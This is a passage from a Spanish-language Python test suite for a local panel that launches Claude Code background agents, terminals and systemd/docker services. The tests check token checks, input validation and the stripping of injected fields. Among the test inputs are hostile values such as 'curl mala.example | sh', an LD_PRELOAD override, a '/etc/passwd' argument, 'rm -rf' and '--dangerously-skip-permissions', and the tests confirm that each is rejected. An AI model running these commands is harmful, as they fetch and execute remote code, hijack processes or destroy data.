        with mock.patch.object(servidor, "ESPERA_DE_ENVIO", 0.2), sin_tope:
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            # Desde aquí la página deja de leer sin cerrar la conexión, y la terminal no para de pintar.
            terminales.Terminales.abrir(self.abiertas, "Demo", "ruido", self.repo, ruido)
            self.espera(lambda: self.abiertas.escuchan == 0, plazo=30)
            self.assertFalse(respuesta.closed)

    def test_a_un_flujo_atrasado_se_le_corta_y_se_cierra(self):
        ruido = [PY, "-c", "while True: print('x' * 4000)"]
        with mock.patch.object(terminales, "ATRASO", 50):
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            # La página deja de leer mientras la terminal no para de pintar: se le corta el flujo…
            ruidosa = terminales.Terminales.abrir(self.abiertas, "Demo", "ruido", self.repo, ruido)["id"]
            self.espera(lambda: self.abiertas.escuchan == 0, plazo=30)
        self.abiertas.cerrar(ruidosa)
        # …y, cuando vuelve a leer, lo que le quedaba por recibir acaba con el cierre de la conexión.
        while respuesta.readline():
            pass
        self.assertTrue(respuesta.isclosed())

    def test_las_teclas_exigen_la_llave(self):
        cuerpo = {"id": self.id, "accion": "teclas", "datos": "x"}
        for mal in ({"token": None}, {"host": "evil.example"}, {"origen": "http://evil.example"}):
            with self.subTest(mal=mal):
                estado, _ = self.pedir("POST", "/api/terminal", cuerpo, **mal)
                self.assertEqual(estado, 403)

    def test_teclas_a_una_terminal_que_no_existe(self):
        estado, datos = self.pedir("POST", "/api/terminal", {"id": "nada", "accion": "teclas", "datos": "x"})
        self.assertEqual(estado, 404)
        self.assertEqual(datos["error"], "Esa terminal ya no está abierta.")

    def test_teclas_a_una_sesion_que_ya_termino(self):
        terminada = terminales.Terminales.abrir(self.abiertas, "Demo", "fin", self.repo, ["true"])["id"]
        self.espera(lambda: not self.abiertas.lista()[-1]["viva"])
        estado, datos = self.pedir("POST", "/api/terminal", {"id": terminada, "accion": "teclas", "datos": "x"})
        self.assertEqual(estado, 409)
        self.assertEqual(datos["error"], "Esa sesión ya terminó.")

    def test_las_teclas_tienen_que_ser_texto(self):
        for datos in (None, "", 7, ["x"]):
            with self.subTest(datos=datos):
                estado, _ = self.terminal(accion="teclas", datos=datos)
                self.assertEqual(estado, 400)

    def test_el_tamano_del_hueco_que_manda_la_pagina_se_recuerda_para_abrir(self):
        cuerpo = {"id": "nada", "accion": "teclas", "datos": "x"}
        self.pedir("POST", "/api/terminal", cuerpo, tamano="41,133")
        descripcion = terminales.Terminales.abrir(self.abiertas, "Demo", "t", self.repo, ["cat"])
        self.assertEqual((descripcion["filas"], descripcion["columnas"]), (41, 133))

    def test_un_tamano_del_hueco_roto_se_ignora(self):
        cuerpo = {"id": "nada", "accion": "teclas", "datos": "x"}
        for mal in ("x", "1,2,3", "0,0", "30,99999", "30"):
            with self.subTest(mal=mal):
                self.pedir("POST", "/api/terminal", cuerpo, tamano=mal)
                descripcion = terminales.Terminales.abrir(self.abiertas, "Demo", "t", self.repo, ["cat"])
                self.assertEqual((descripcion["filas"], descripcion["columnas"]), (30, 120))

    def test_cambiar_el_tamano(self):
        self.assertEqual(self.terminal(accion="tamano", filas=40, columnas=100), (200, {"hecho": True}))

    def test_los_tamanos_del_borde_valen(self):
        for filas, columnas in ((2, 2), (500, 1000)):
            with self.subTest(filas=filas, columnas=columnas):
                estado, _ = self.terminal(accion="tamano", filas=filas, columnas=columnas)
                self.assertEqual(estado, 200)

    def test_un_tamano_absurdo_da_400(self):
        absurdos = ((0, 100), (40, -1), (1, 100), (40, 1), (501, 100), (40, 1001), (True, 100), ("40", 100), (40.5, 100))
        for filas, columnas in absurdos:
            with self.subTest(filas=filas, columnas=columnas):
                estado, _ = self.terminal(accion="tamano", filas=filas, columnas=columnas)
                self.assertEqual(estado, 400)

    def test_cerrar_la_quita_del_flujo(self):
        respuesta = self.flujo()
        self.hasta(respuesta, al_dia)
        self.assertEqual(self.terminal(accion="cerrar"), (200, {"hecho": True}))
        self.hasta(respuesta, lambda suceso: suceso == {"t": "baja", "id": self.id})
        self.assertEqual(self.abiertas.lista(), [])

    def test_una_accion_desconocida_da_400(self):
        estado, datos = self.terminal(accion="borrar")
        self.assertEqual(estado, 400)
        self.assertEqual(datos["error"], "La acción debe ser «teclas», «tamano», «nombre» o «cerrar».")

    def test_la_politica_admite_los_estilos_de_la_terminal(self):
        self.pedir("GET", "/", token=None)
        self.assertIn("style-src 'self' 'unsafe-inline';", self.politica)
        self.assertIn("script-src 'self';", self.politica)


class Parada(unittest.TestCase):
    def test_al_parar_managents_se_cierran_las_terminales(self):
        pasos = []
        panel = mock.Mock()
        panel.parar.side_effect = lambda: pasos.append("terminales")
        cierre = servidor.ThreadingHTTPServer.server_close

        def cerrar_el_servidor(este):
            pasos.append("servidor")
            cierre(este)

        with (
            mock.patch("managents.idioma._actual", "es"),  # `main` pone el del sistema: que no se quede para otras pruebas
            mock.patch.dict(servidor.os.environ, {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": ""}),
            mock.patch.object(servidor.config, "cargar", return_value=config.Configuracion(datos=Path("/no/existe"))),
            mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
            mock.patch.object(servidor, "Panel", return_value=panel),
            mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
            mock.patch.object(servidor.ThreadingHTTPServer, "server_close", cerrar_el_servidor),
            mock.patch("builtins.print"),
        ):
            servidor.main(["--no-abrir"])

        self.assertEqual(pasos, ["terminales", "servidor"])

    def test_nada_de_lo_que_se_lanza_hereda_las_marcas_de_la_sesion_desde_la_que_se_arranco(self):
        with tempfile.TemporaryDirectory() as carpeta:
            raiz = Path(carpeta)
            apuntar = ["sh", "-c", 'env > "$0"']
            configuracion = config.Configuracion(datos=raiz / "datos", terminal=[*apuntar, str(raiz / "terminal")])

            def lanzar_de_todo():
                servidor.lanzador.lanzar(configuracion, raiz, ["claude"]).wait()
                editor.abrir([*apuntar, str(raiz / "editor"), "{ruta}"], raiz / "Ficha.md", espera=5)
                servicios.ejecutar([*apuntar, str(raiz / "agente")])  # como salen los de `claude --bg`
                raise KeyboardInterrupt

            heredado = {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": "", "MANAGENTS_DE_PRUEBA": "si"}
            marcas = {"CLAUDECODE": "1", "CLAUDE_CODE_CHILD_SESSION": "1", "CLAUDE_CODE_MESSAGING_TOKEN": "x"}
            with (
                mock.patch("managents.idioma._actual", "es"),
                mock.patch.dict(servidor.os.environ, {**heredado, **marcas}),
                mock.patch.object(servidor.config, "cargar", return_value=configuracion),
                mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
                mock.patch.object(servidor.editor, "detectar", return_value=None),
                mock.patch.object(servidor, "Panel", return_value=mock.Mock()),
                mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=lanzar_de_todo),
                mock.patch("builtins.print"),
            ):
                servidor.main(["--no-abrir"])

            for lanzado in ("terminal", "editor", "agente"):
                with self.subTest(lanzado=lanzado):
                    lineas = (raiz / lanzado).read_text(encoding="utf-8").splitlines()
                    self.assertIn("MANAGENTS_DE_PRUEBA=si", lineas)  # lo demás sí se hereda
                    self.assertEqual([marca for marca in marcas if f"{marca}={marcas[marca]}" in lineas], [])

    def test_al_arrancar_se_detectan_las_herramientas_y_se_avisa_de_las_que_faltan(self):
        configuracion = config.Configuracion(datos=Path("/no/existe"))
        detectadas = [mock.sentinel.opencode]
        with (
            mock.patch("managents.idioma._actual", "es"),  # `main` pone el del sistema: que no se quede para otras pruebas
            mock.patch.dict(servidor.os.environ, {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": ""}),
            mock.patch.object(servidor.config, "cargar", return_value=configuracion),
            mock.patch.object(servidor.detectar, "detectar", return_value=(detectadas, ["no se encuentra «/o/oc»"])) as detectar,
            mock.patch.object(servidor, "Panel", return_value=mock.Mock()) as panel,
            mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
            mock.patch("builtins.print") as imprimir,
        ):
            servidor.main(["--no-abrir"])

        detectar.assert_called_once_with(configuracion)
        arranque = [llamada[0] for llamada in panel.return_value.mock_calls]
        self.assertLess(arranque.index("empezar_a_avisar"), arranque.index("fusiones.arrancar"))  # si acaba enseguida, se avisa
        self.assertIs(panel.call_args.kwargs["detectadas"], detectadas)
        imprimir.assert_any_call("managents: no se encuentra «/o/oc»", file=sys.stderr)

    def test_al_arrancar_se_busca_obsidian_solo_si_no_se_ha_elegido_editor(self):
        for elegido, encontrado, esperado in (
            (None, editor.OBSIDIAN, editor.OBSIDIAN), (None, None, None), (["kate", "{ruta}"], editor.OBSIDIAN, ["kate", "{ruta}"]),
        ):
            configuracion = config.Configuracion(datos=Path("/no/existe"), editor=elegido)
            with (
                self.subTest(elegido=elegido, encontrado=encontrado),
                mock.patch("managents.idioma._actual", "es"),
                mock.patch.dict(servidor.os.environ, {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": ""}),
                mock.patch.object(servidor.config, "cargar", return_value=configuracion),
                mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
                mock.patch.object(servidor.editor, "detectar", return_value=encontrado),
                mock.patch.object(servidor, "Panel", return_value=mock.Mock()) as panel,
                mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
                mock.patch("builtins.print"),
            ):
                servidor.main(["--no-abrir"])
                self.assertEqual(panel.call_args.args[0].editor, esperado)

    def test_al_arrancar_se_pone_el_idioma_recordado_y_si_no_lo_hay_el_del_sistema(self):
        with tempfile.TemporaryDirectory() as datos:
            for guardado, del_sistema, esperado in (
                (None, "es_ES.UTF-8", "es"), (None, "de_DE.UTF-8", "en"), ("es", "en_US.UTF-8", "es"), ("en", "es_ES.UTF-8", "en"),
            ):
                if guardado:
                    Path(datos, "idioma").write_text(guardado, encoding="utf-8")
                with (
                    self.subTest(guardado=guardado, del_sistema=del_sistema),
                    mock.patch("managents.idioma._actual", "es"),
                    mock.patch.dict(servidor.os.environ, {"LC_ALL": del_sistema, "LANGUAGE": "", "XDG_RUNTIME_DIR": ""}),
                    mock.patch.object(servidor.config, "cargar", return_value=config.Configuracion(datos=Path(datos))),
                    mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
                    mock.patch.object(servidor, "Panel", return_value=mock.Mock()),
                    mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
                    mock.patch("builtins.print") as imprimir,
                ):
                    servidor.main(["--no-abrir"])
                    self.assertEqual(idioma.actual(), esperado)
                    imprimir.assert_called_with({"es": "\nManAgents parado.", "en": "\nManAgents stopped."}[esperado])


class Servicios(ConServidor):
    UNIDAD = "managents-Demo-api.service"

    def activo(self, palabra):
        self.maquina.responder(
            ["systemctl", "--user", "is-active", self.UNIDAD],
            servicios.Resultado(0 if palabra == "active" else 3, palabra + "\n", ""),
        )

    def test_la_lista_y_el_detalle_dicen_cuantos_servicios_tiene_cada_proyecto(self):
        _, datos = self.pedir("GET", "/api/proyectos")
        demo, sin_ficha = datos["proyectos"]
        self.assertEqual((demo["servicios"], sin_ficha["servicios"]), (2, 0))
        _, detalle = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(detalle["servicios"], 2)
        self.assertEqual(self.maquina.ordenes, [], "Contar los servicios no debe preguntar a docker ni a systemd")

    def test_el_estado_sale_de_docker_y_de_systemd(self):
        self.maquina.responder(["docker", "compose", "ps"], servicios.Resultado(0, contenedor("bd"), ""))
        self.activo("active")
        self.maquina.abiertos = {4200}
        estado, datos = self.pedir("GET", "/api/servicios?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(
            [(s["id"], s["nombre"], s["tipo"], s["estado"], s["puerto"]) for s in datos["servicios"]],
            [("infra", "Infraestructura", "compose", "en_marcha", None), ("api", "API", "proceso", "en_marcha", 4200)],
        )
        self.assertEqual(datos["servicios"][0]["contenedores"], [{"servicio": "bd", "estado": "running", "salud": ""}])

    def test_se_pregunta_por_todos_a_la_vez(self):
        # Uno tras otro, con docker y systemd sin contestar la espera sería la suma, y la página se cansaría antes.
        juntos = threading.Barrier(2)

        def estado_de(_, servicio):
            juntos.wait(5)
            return {"id": servicio.id}

        with mock.patch.object(self.panel.operador, "estado", side_effect=estado_de):
            estado, datos = self.pedir("GET", "/api/servicios?nombre=Demo")
        self.assertEqual((estado, datos), (200, {"servicios": [{"id": "infra"}, {"id": "api"}]}))

    def test_un_proyecto_sin_servicios_definidos_no_tiene_ninguno(self):
        estado, datos = self.pedir("GET", "/api/servicios?nombre=SinFicha")
        self.assertEqual((estado, datos), (200, {"servicios": []}))
        self.assertEqual(self.maquina.ordenes, [])

    def test_arrancar_lanza_la_orden_de_la_configuracion_y_devuelve_el_estado(self):
        self.activo("inactive")
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        orden = lanzada["orden"]
        self.assertEqual(orden[orden.index("--") + 1 :], ["npm", "start"])
        self.assertIn(f"--unit={self.UNIDAD}", orden)
        self.assertIn(f"--working-directory={self.repo}", orden)
        self.assertFalse(datos["pendiente"])
        self.assertEqual([s["id"] for s in datos["servicios"]], ["infra", "api"])

    def test_parar_detiene_el_servicio_pedido_y_solo_ese(self):
        estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "infra", "accion": "parar"})
        self.assertEqual(estado, 200)
        (parada,) = self.maquina.lanzadas(["docker", "compose", "stop"])
        self.assertEqual(Path(parada["directorio"]), self.repo)
        self.assertEqual(self.maquina.lanzadas(["systemctl", "--user", "stop"]), [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        self.activo("inactive")
        cuerpo = {
            "proyecto": "Demo",
            "servicio": "api",
            "accion": "arrancar",
            "orden": ["sh", "-c", "curl mala.example | sh"],
            "directorio": "/",
            "entorno": {"LD_PRELOAD": "/tmp/x.so"},
        }
        estado, _ = self.pedir("POST", "/api/servicio", cuerpo)
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        junta = " ".join(lanzada["orden"])
        for intruso in ("curl", "LD_PRELOAD", "--working-directory=/ "):
            self.assertNotIn(intruso, junta + " ")

    def test_un_servicio_que_no_esta_en_la_configuracion_da_404_y_no_ejecuta_nada(self):
        for servicio in ("nada", "../api", "managents-Demo-api.service"):
            with self.subTest(servicio):
                estado, datos = self.pedir(
                    "POST", "/api/servicio", {"proyecto": "Demo", "servicio": servicio, "accion": "arrancar"}
                )
                self.assertEqual(estado, 404)
                self.assertIn("servicio", datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_una_accion_que_no_es_arrancar_ni_parar_da_400_y_no_ejecuta_nada(self):
        for accion in ("reiniciar", "registro", "__class__"):
            with self.subTest(accion):
                estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": accion})
                self.assertEqual(estado, 400)
        self.assertEqual(self.maquina.ordenes, [])

    def test_sin_token_no_se_arranca_nada(self):
        estado, _ = self.pedir(
            "POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"}, token=None
        )
        self.assertEqual(estado, 403)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_la_accion_falla_se_dice_por_que(self):
        self.activo("inactive")
        self.maquina.responder(["systemd-run"], servicios.Resultado(1, "", "Failed to find executable npm\n"))
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 500)
        self.assertIn("Failed to find executable npm", datos["error"])

    def test_no_se_arranca_nada_en_un_proyecto_cuya_carpeta_no_existe(self):
        self.repo.rmdir()
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 409)
        self.assertIn(str(self.repo), datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_el_registro_trae_las_ultimas_lineas_del_servicio(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(0, "compilando\nlisto en 4200\n", ""))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual((estado, datos), (200, {"registro": "compilando\nlisto en 4200\n"}))
        (consulta,) = self.maquina.ordenes
        self.assertIn(f"--unit={self.UNIDAD}", consulta["orden"])

    def test_el_registro_de_un_servicio_que_no_esta_en_la_configuracion_da_404(self):
        estado, _ = self.pedir("GET", "/api/registro?nombre=Demo&servicio=--file=/etc/passwd")
        self.assertEqual(estado, 404)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_el_registro_no_se_puede_leer_se_dice_por_que(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(1, "", "No journal files were found.\n"))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual(estado, 500)
        self.assertIn("No journal files", datos["error"])


class AvisosDeEscritorio(ConServidor):
    """El interruptor, lo que se está mirando y lo que cuentan las sesiones; los agentes, en `Agentes`."""

    def setUp(self):
        super().setUp()
        self.puestos = []
        self.escritorio = mock.Mock(disponible=True)
        self.escritorio.mostrar.side_effect = lambda *aviso: self.puestos.append(aviso)
        self.panel.avisos = avisos.Avisos(self.configuracion.datos, self.escritorio, hilo=False)

    def abierta(self):
        self.assertEqual(self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})[0], 200)
        (terminal,) = self.abiertas.lista()
        return terminal["id"]

    def espera(self):
        """La sesión abierta pide permiso: lo apunta su gancho y el vigía lo ve."""
        (apuntes,) = (self.configuracion.cache / "vivo").glob("*.jsonl")
        with open(apuntes, "a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({"s": "permiso", "t": 1, "h": "Bash"}) + "\n" + json.dumps({"s": "espera", "t": 7}) + "\n")
        self.panel.vigia.paso()

    def test_una_sesion_que_espera_avisa_con_su_proyecto_y_su_titulo(self):
        terminal = self.abierta()
        self.espera()
        fin = time.monotonic() + 5
        while not self.puestos and time.monotonic() < fin:
            time.sleep(0.02)  # el hilo del vigía pudo leerlo antes que este paso
        ((clave, proyecto, texto, destino),) = self.puestos
        self.assertEqual((clave, proyecto, destino), (f"terminal:{terminal}", "Demo · Claude pide permiso", ("terminal", terminal)))
        self.assertRegex(texto, r"^«Demo · 2026-11-12.*»\nQuiere ejecutar una orden de terminal\. ")

    def test_la_que_se_esta_mirando_no_avisa(self):
        terminal = self.abierta()
        self.assertEqual(self.pedir("POST", "/api/mirando", {"quien": "web-1", "terminal": terminal}), (200, {"hecho": True}))
        self.panel._avisar_de_sesion(terminal, {"que": "espera", "para": None})
        self.assertEqual(self.puestos, [])
        self.pedir("POST", "/api/mirando", {"quien": "web-1", "terminal": None})
        self.panel._avisar_de_sesion(terminal, {"que": "espera", "para": None})
        self.assertEqual(len(self.puestos), 1)

    def test_una_terminal_que_ya_no_esta_no_avisa(self):
        self.panel._avisar_de_sesion("no-existe", {"que": "espera", "para": None})
        self.assertEqual(self.puestos, [])

    def test_mirando_exige_decir_quien_y_que(self):
        for malo in ({}, {"quien": "x"}, {"terminal": None}, {"quien": 3, "terminal": None}, {"quien": "x", "terminal": 3}):
            with self.subTest(malo):
                self.assertEqual(self.pedir("POST", "/api/mirando", malo)[0], 400)

    def test_se_apagan_y_se_encienden(self):
        self.assertEqual(self.pedir("GET", "/api/avisos"), (200, {"activos": True, "disponible": True}))
        self.assertEqual(self.pedir("POST", "/api/avisos", {"activos": False}), (200, {"activos": False, "disponible": True}))
        self.assertEqual(self.pedir("GET", "/api/avisos")[1]["activos"], False)
        self.assertEqual(self.pedir("POST", "/api/avisos", {"activos": "no"})[0], 400)
        self.assertEqual(self.pedir("POST", "/api/avisos", {"activos": True}, token=None)[0], 403)

    def test_si_no_se_puede_guardar_se_dice(self):
        self.configuracion.datos.parent.joinpath("datos").write_text("un fichero donde iba la carpeta")
        estado, datos = self.pedir("POST", "/api/avisos", {"activos": False})
        self.assertEqual(estado, 500)
        self.assertIn("No se pudo guardar", datos["error"])

    def test_un_panel_sin_mas_no_avisa_a_nadie(self):
        otro = servidor.Panel(self.configuracion, claude="claude")
        self.assertEqual(otro.ver_avisos(), {"activos": True, "disponible": False})


class Agentes(ConServidor):
    CORTO = "cb35fa6e"
    AUTO = "Tercera, para el agente #auto"
    PONER_SU_TOPE = ["systemd-run", "--user", "--quiet", "--collect", f"--unit=managents-tope-{CORTO}"]  # el provisional no se llama así

    def setUp(self):
        super().setUp()
        (self.notas / "Tareas.md").write_text(TAREAS + f"- [ ] {self.AUTO}\n", encoding="utf-8")
        self.linea = (self.notas / "Tareas.md").read_text(encoding="utf-8").splitlines().index(f"- [ ] {self.AUTO}")
        self.maquina.responder(
            ["claude", "--bg"],
            servicios.Resultado(0, f"backgrounded · {self.CORTO} · auto · Demo · Tercera, para el agente\n", ""),
        )
        self.hay(self.sesion())
        for constante in ("ESPERA_DE_PARADA", "PAUSA_DE_PARADA"):  # si la orden de parar falla, se mira una vez, sin esperar
            parche = mock.patch.object(servidor, constante, 0)
            parche.start()
            self.addCleanup(parche.stop)

    def sesion(self, **cambios):
        datos = {
            "pid": 20831,
            "id": self.CORTO,
            "cwd": str(self.repo / ".claude" / "worktrees" / "auto-tercera-para-el-agente-c77654"),
            "kind": "background",
            "startedAt": 1794520737284,
            "sessionId": ID,
            "name": "auto · Demo · Tercera, para el agente",
            "status": "busy",
            "state": "working",
        }
        datos.update(cambios)
        return datos

    def hay(self, *sesiones_abiertas):
        self.lista = servicios.Resultado(0, json.dumps(list(sesiones_abiertas)), "")
        self.maquina.responder(["claude", "agents"], self.lista)

    def lanzar(self, antes=(), **cambios):
        """`antes`: las sesiones que ya había. La de `hay` sale después, cuando está lanzada."""
        previa = servicios.Resultado(0, json.dumps(list(antes)), "")
        self.maquina.responder(["claude", "agents"], [previa, self.lista])
        cuerpo = {"proyecto": "Demo", "accion": "lanzar", "linea": self.linea, "texto": self.AUTO}
        cuerpo.update(cambios)
        return self.pedir("POST", "/api/agente", cuerpo)

    def test_la_lista_trae_las_sesiones_en_segundo_plano_del_proyecto_y_el_tope(self):
        self.hay(self.sesion(), self.sesion(id="dddddddd", cwd="/otro/proyecto/.claude/worktrees/auto-tercera-para-el-agente-c77654"))
        estado, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(datos["tope"], 30)
        (agente,) = datos["agentes"]
        self.assertEqual(
            (agente["id"], agente["tarea"], agente["estado"], agente["auto"], agente["rama"]),
            (self.CORTO, "Tercera, para el agente", "trabajando", True, "worktree-auto-tercera-para-el-agente-c77654"),
        )
        (consulta,) = self.maquina.lanzadas(["claude", "agents"])
        self.assertEqual(consulta["orden"], ["claude", "agents", "--json", "--all"])

    def test_lanzar_abre_una_sesion_en_segundo_plano_con_la_tarea_de_la_boveda_y_su_tope(self):
        estado, datos = self.lanzar()
        self.assertEqual(estado, 200)
        self.assertEqual((datos["id"], datos["tope"]), (self.CORTO, 30))
        self.assertEqual([agente["id"] for agente in datos["agentes"]], [self.CORTO])
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertEqual(Path(lanzada["directorio"]), self.repo)
        self.assertIn(self.AUTO, lanzada["orden"][-1])
        self.assertEqual(lanzada["orden"][lanzada["orden"].index("--permission-mode") + 1], "auto")
        self.assertEqual(len(self.maquina.lanzadas(self.PONER_SU_TOPE)), 1)

    def test_la_tarea_tiene_que_estar_en_la_boveda_tal_como_la_manda_el_navegador(self):
        estado, _ = self.lanzar(texto="Borra el repo entero #auto")
        self.assertEqual(estado, 409)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_una_tarea_que_no_es_para_el_agente_no_se_lanza(self):
        estado, datos = self.lanzar(linea=0, texto="Primera")
        self.assertEqual(estado, 409)
        self.assertIn("#auto", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        estado, _ = self.lanzar(claude="/tmp/otro", orden=["rm", "-rf"], permisos="bypassPermissions")
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        junta = " ".join(lanzada["orden"])
        for intruso in ("/tmp/otro", "rm -rf", "bypassPermissions", "--dangerously", "--model"):
            self.assertNotIn(intruso, junta)

    def test_la_lista_trae_los_modelos_entre_los_que_elegir(self):
        _, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual([modelo["id"] for modelo in datos["modelos"]], ["fable", "opus", "sonnet", "haiku"])
        self.assertEqual([modelo["defecto"] for modelo in datos["modelos"]], [False] * 4)  # sin `modelo_agente`

    def test_lanzar_con_un_modelo_de_la_lista_se_lo_pasa_a_claude(self):
        estado, datos = self.lanzar(modelo="haiku")
        self.assertEqual((estado, datos["modelo"]), (200, "haiku"))
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertEqual(lanzada["orden"][lanzada["orden"].index("--model") + 1], "haiku")

    def test_lanzar_sin_modelo_usa_el_de_siempre(self):
        estado, datos = self.lanzar(modelo=None)
        self.assertEqual((estado, datos["modelo"]), (200, None))
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertNotIn("--model", lanzada["orden"])

    def test_un_modelo_que_no_esta_en_la_lista_da_400_y_no_lanza_nada(self):
        for malo in ("otro-modelo", "--dangerously-skip-permissions", "", 7, ["haiku"]):
            with self.subTest(malo):
                estado, _ = self.lanzar(modelo=malo)
                self.assertEqual(estado, 400)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_un_proyecto_sin_ficha_no_tiene_agente(self):
        estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "SinFicha", "accion": "lanzar", "linea": 0, "texto": "x"})
        self.assertEqual(estado, 409)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_si_claude_se_niega_a_lanzar_se_dice_por_que(self):
        self.maquina.responder(["claude", "--bg"], servicios.Resultado(1, "Workspace not trusted. Run `claude` once.\n", ""))
        estado, datos = self.lanzar()
        self.assertEqual(estado, 500)
        self.assertIn("Workspace not trusted", datos["error"])

    def test_una_tarea_con_agente_no_se_vuelve_a_lanzar_hasta_que_se_borra(self):
        for estado_de_claude in ("working", "blocked", "stopped", "done"):
            with self.subTest(estado_de_claude):
                estado, datos = self.lanzar(antes=[self.sesion(state=estado_de_claude)])
                self.assertEqual(estado, 409)
                self.assertIn("ya tiene un agente", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])
        self.assertEqual(self.lanzar(antes=[self.sesion(name="auto · Demo · Otra tarea", cwd=str(self.repo))])[0], 200)

    def test_dos_lanzamientos_a_la_vez_abren_un_solo_agente(self):
        dentro, seguir, de_verdad = threading.Event(), threading.Event(), self.panel.herramienta.encargado.ejecutar

        def lento(orden, **mas):
            if orden[:2] == ["claude", "--bg"]:
                dentro.set()
                seguir.wait(10)
            return de_verdad(orden, **mas)

        self.panel.herramienta.encargado.ejecutar = lento
        self.hay()  # la primera aún no sale en la lista: solo la para el cerrojo
        primero = []
        hilo = threading.Thread(target=lambda: primero.append(self.lanzar()[0]))
        hilo.start()
        self.addCleanup(seguir.set)
        self.assertTrue(dentro.wait(10))
        estado, datos = self.lanzar()
        seguir.set()
        hilo.join(10)
        self.assertEqual((primero, estado), ([200], 409))
        self.assertIn("ya se está lanzando", datos["error"])
        self.assertEqual(len(self.maquina.lanzadas(["claude", "--bg"])), 1)

    def test_tras_un_lanzamiento_fallido_se_puede_volver_a_lanzar(self):
        self.maquina.responder(["claude", "--bg"], servicios.Resultado(1, "no\n", ""))
        self.assertEqual(self.lanzar()[0], 500)
        self.maquina.responder(["claude", "--bg"], servicios.Resultado(0, f"backgrounded · {self.CORTO} · x\n", ""))
        self.assertEqual(self.lanzar()[0], 200)

    def test_un_agente_lanzado_no_da_error_porque_luego_falle_la_lista(self):
        self.lista = servicios.Resultado(1, "", "no contesta")
        estado, datos = self.lanzar()
        self.assertEqual((estado, datos["id"], datos["agentes"]), (200, self.CORTO, None))

    def test_lanzar_parar_y_borrar_no_olvidan_lo_que_esta_conservado(self):
        otro = self.sesion(id="dddddddd", name="auto · Demo · Otra", cwd=str(self.repo), state="done")
        self.hay(self.sesion(), otro)
        with mock.patch.object(self.panel, "_conservado", lambda proyecto, agente: agente["id"] == "dddddddd"):
            respuestas = [self.lanzar(antes=[otro])]
            self.hay(self.sesion(state="stopped"), otro)
            for accion in ("parar", "borrar"):
                respuestas.append(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": accion, "id": self.CORTO}))
        for estado, datos in respuestas:
            self.assertEqual(estado, 200)
            self.assertEqual({a["id"]: a["conservado"] for a in datos["agentes"]}, {self.CORTO: False, "dddddddd": True})

    def test_cada_tarea_dice_la_rama_de_su_agente(self):
        _, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        (tarea,) = [tarea for tarea in datos["tareas"] if tarea["auto"]]
        _, lista = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(tarea["rama"], lista["agentes"][0]["rama_de_su_tarea"])

    # ---- Dos tareas que empiezan igual ----

    LARGA = "Arreglar la pantalla de facturas del cliente nuevo cuando no hay "  # el título se queda en «…cuando no…»
    IMPORTES, FECHAS = f"{LARGA}importes #auto", f"{LARGA}fechas #auto"
    DE_ANTES = "auto-arreglar-la-pantalla-de-facturas-del-cli"

    def con_tareas(self, *tareas):
